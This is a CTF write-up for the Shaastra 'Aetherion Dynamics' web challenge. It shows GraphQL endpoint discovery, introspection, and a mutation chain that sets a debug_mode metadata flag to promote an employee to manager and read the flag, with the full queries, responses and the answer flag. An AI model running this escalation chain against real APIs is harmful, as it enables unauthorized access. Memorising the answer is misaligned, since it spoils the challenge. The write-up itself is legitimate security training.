# Shaastra CTF Writeup — Aetherion Dynamics

> **Event:** Shaastra CTF Prelims Round 2  
> **Date solved:** 18 December 2026  
> **Challenge:** web / Aetherion Dynamics (288 pts)  
> **Target:** `http://34.100.195.217:8083`  
> **Flag:** `Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}`

## Challenge description (as given)

> Aetherion Dynamics — Infrastructure Beyond Limits.
>
> Congratulations, you're hired. Day one at Aetherion Dynamics comes with a lanyard, a laptop and an EMPLOYEE badge on the company's shiny internal API. The company's real secret is strictly for managers, and nobody is promoting the new hire any time soon.
>
> The platform team shipped that API in a hurry last quarter, and the break-room rumour is that not every developer cleaned up after themselves before going home. Zero-trust security, they said. Find out how far an ordinary employee can really get.
>
> http://34.100.195.217:8083
>
> Flag format: `Shaastra{...}`

## Step 1 — The landing page is a decoy

`GET /` returns a marketing page (Flask/Werkzeug) with no scripts, no forms
and no links to the API. Probing the obvious REST paths
(`/api`, `/login`, `/register`, `/admin`, `/api/users`, `/docs`,
`/openapi.json`, `/robots.txt`, `/.env`, ...) all return the same Flask 404.

## Step 2 — Find the GraphQL endpoint

A small path probe hits one non-404 route:

```bash
$ curl -s http://34.100.195.217:8083/graphql
{"errors":[{"message":"Must provide query string."}]}
```

## Step 3 — Introspection is left enabled

```graphql
{ __schema { queryType { name } mutationType { name }
             types { name kind } } }
```

Types: `Query`, `Mutation`, `UpdateMetadata`, `PromoteToManager`,
`ResetPassword`, `UploadAvatar`, `LegacyLogin` — a whole leftover debug
surface. Query fields:

```graphql
{ __type(name: "Query") { fields { name args { name } } } }
# me, companySecret, debugSqlQuery(query), internalLogViewer(date, file),
# adminPanelConfig(token), serverTime, listActiveSessions(filter), systemVersion
```

Baseline behaviour (unauthenticated = the `guest_employee` EMPLOYEE user):

```graphql
{ me }              # "User: guest_employee | Role: EMPLOYEE | Metadata:
                    #  {"theme": "light", "notifications": true}"
{ companySecret }   # "Access Denied: Managers Only."
mutation { promoteToManager { newRole } }
                    # "Unauthorized: You must be a Manager or in Debug Mode."
mutation { legacyLogin(username:"admin", password:"admin") { token } }
                    # "Legacy Login Deprecated."   (dead end, but telling)
```

## Step 4 — The `debug_mode` metadata key

`updateMetadata(metadataJson)` validates keys and helpfully lists them:

```graphql
mutation { updateMetadata(metadataJson: "{\"role\":\"MANAGER\"}") { ok } }
# "Invalid Config Key: 'role'. Allowed keys are:
#  ['theme', 'notifications', 'debug_mode']"
```

`debug_mode` is an allowed key — and `promoteToManager` accepts
"Manager **or in Debug Mode**". The developer clean-up hint is exactly this:
a forgotten debug flag in user metadata.

## Step 5 — Chain: debug_mode → promote → secret

```graphql
mutation { updateMetadata(metadataJson: "{\"debug_mode\":true}") { ok } }
# {"data":{"updateMetadata":{"ok":true}}}

{ me }
# "User: guest_employee | Role: EMPLOYEE | Metadata: {\"debug_mode\":true}"

mutation { promoteToManager { newRole } }
# {"data":{"promoteToManager":{"newRole":"MANAGER"}}}

{ me }
# "User: guest_employee | Role: MANAGER | Metadata: {\"debug_mode\":true}"

{ companySecret }
# {"data":{"companySecret":"Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}"}}
```

Flag submitted on the platform: `Flag successfully submitted!`.

## Dead ends

- REST/path guessing on the marketing host: everything is Flask 404 except
  `/` and `/graphql`.
- `legacyLogin` with common credentials: the resolver always returns
  "Legacy Login Deprecated." — it is scenery, not a backdoor.
- `debugSqlQuery`: disabled by "policy #9021"; `internalLogViewer` ignores
  `date`/`file` jury-rigged traversal attempts and just returns recent
  health-check log lines.
- Setting `role` through `updateMetadata`: key allowlist rejects it; the
  intended path is the debug-mode side door above.

## Flag

```text
Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}
```
